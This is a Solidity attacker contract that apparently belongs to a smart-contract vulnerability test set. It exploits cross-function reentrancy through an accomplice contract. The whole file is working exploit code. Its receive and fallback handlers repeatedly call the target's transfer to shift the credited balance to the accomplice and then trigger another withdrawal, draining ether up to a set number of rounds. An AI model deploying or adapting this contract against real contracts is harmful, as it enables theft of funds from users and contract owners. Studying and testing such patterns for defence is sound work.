// SPDX-License-Identifier: MIT
// Attacker for Reentrancy_cross_function
// Pattern: cross_function (with Accomplice contract)
pragma solidity ^0.8.20;

interface IReentrancy_cross_function {
    function deposit() external payable;
    function withdrawBalance() external;
    function transfer(address to, uint256 amount) external;
}

interface IAccomplice {
    function setAttackAmount(uint256 _amount) external;
    function doWithdraw() external;
}

contract Reentrancy_cross_function_Attacker {
    IReentrancy_cross_function public target;
    IAccomplice public accomplice;
    uint256 public attackAmount;
    uint256 public attackCount;
    uint256 public maxAttacks;

    constructor(address _target, uint256 _maxAttacks) {
        target = IReentrancy_cross_function(_target);
        maxAttacks = _maxAttacks;
    }

    function setAccomplice(address _accomplice) external {
        accomplice = IAccomplice(_accomplice);
    }

    function deposit() external {
        uint256 amount = address(this).balance;
        require(amount > 0, "no ether to deposit");
        attackAmount = amount;
        attackCount = 0;
        accomplice.setAttackAmount(amount);
        target.deposit{value: amount}();
    }

    function triggerAttack() external {
        target.withdrawBalance();
    }

    /// @dev receive は target からの withdrawBalance と accomplice からの ETH 転送の両方で呼ばれる
    ///      毎回 transfer(accomplice) + accomplice.doWithdraw() で連鎖を継続
    receive() external payable {
        _onEtherReceived();
    }

    /// @dev 0.4.x の call.value()("") は非空データを送るため fallback が呼ばれる
    fallback() external payable {
        _onEtherReceived();
    }

    function _onEtherReceived() internal {
        attackCount++;
        if (attackCount < maxAttacks) {
            target.transfer(address(accomplice), attackAmount);
            accomplice.doWithdraw();
        }
    }
}
